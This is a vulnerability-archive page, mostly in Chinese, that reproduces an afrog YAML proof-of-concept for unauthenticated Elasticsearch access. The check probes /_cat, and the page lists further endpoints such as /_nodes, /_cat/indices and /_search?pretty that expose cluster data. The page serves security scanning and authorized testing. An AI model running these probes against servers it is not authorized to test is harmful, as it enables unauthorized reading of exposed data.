---
title: 'elasticsearch-unauth: ElasticSearch Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: elasticsearch
product: Elasticsearch
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/elasticsearch-unauth.yaml
biupoc_url: https://poc.biu.life/ti/qmv0HiOw60YL8OeHh_l1Oo1hrKRqiB1kpFURfXZ7D2Q1wjxWiBjEx_liIi1Z_2MAbky0ZXI24S9BBEccOnuixaox_ZpH_ebmCrk
references:
- https://www.tenable.com/plugins/nessus/101025
- https://discuss.elastic.co/t/elastic-search-unrestricted-information-disclosure-vulnerability-version-7-16-2/377920
- https://community.dataminer.services/question/elasticsearch-unrestricted-access-information-disclosure/
- https://discuss.elastic.co/t/elastic-6-6-elasticsearch-unrestricted-access-information-disclosure/211579
- https://www.sentinelone.com/vulnerability-database/cve-2020-7021/
- https://vulners.com/nessus/ELASTICSEARCH_UNPROTECTED.NASL
- https://cloudsecurityalliance.org/articles/the-dangers-of-exposed-elasticsearch-instances
- https://www.acunetix.com/vulnerabilities/web/elasticsearch-service-accessible/
---

# elasticsearch-unauth: ElasticSearch Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qmv0HiOw60YL8OeHh_l1Oo1hrKRqiB1kpFURfXZ7D2Q1wjxWiBjEx_liIi1Z_2MAbky0ZXI24S9BBEccOnuixaox_ZpH_ebmCrk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Elasticsearch
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

/_nodes #查看节点数据/_cat/indices #索引_cat/indices/_plugin/head/_nodes//_status/_search?pretty

## PoC

```yaml
id: elasticsearch-unauth

info:
  name: ElasticSearch Information Disclosure
  author: p0wd3r
  severity: high
  verified: true
  description: |-
    /_nodes #查看节点数据
    /_cat/indices #索引
    _cat/indices
    /_plugin/head
    /_nodes/
    /_status
    /_search?pretty
  tags: elasticsearch,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /_cat
    expression: response.status == 200 && response.body.bcontains(b"/_cat/master")
expression: r0()
```

独立文件：[`pocs/2025/2025_elasticsearch-unauth-elasticsearch-information-disclosure.yaml`](../../pocs/2025/2025_elasticsearch-unauth-elasticsearch-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/elasticsearch-unauth.yaml
- https://www.tenable.com/plugins/nessus/101025
- https://discuss.elastic.co/t/elastic-search-unrestricted-information-disclosure-vulnerability-version-7-16-2/377920
- https://community.dataminer.services/question/elasticsearch-unrestricted-access-information-disclosure/
- https://discuss.elastic.co/t/elastic-6-6-elasticsearch-unrestricted-access-information-disclosure/211579
- https://www.sentinelone.com/vulnerability-database/cve-2020-7021/
- https://vulners.com/nessus/ELASTICSEARCH_UNPROTECTED.NASL
- https://cloudsecurityalliance.org/articles/the-dangers-of-exposed-elasticsearch-instances
- https://www.acunetix.com/vulnerabilities/web/elasticsearch-service-accessible/
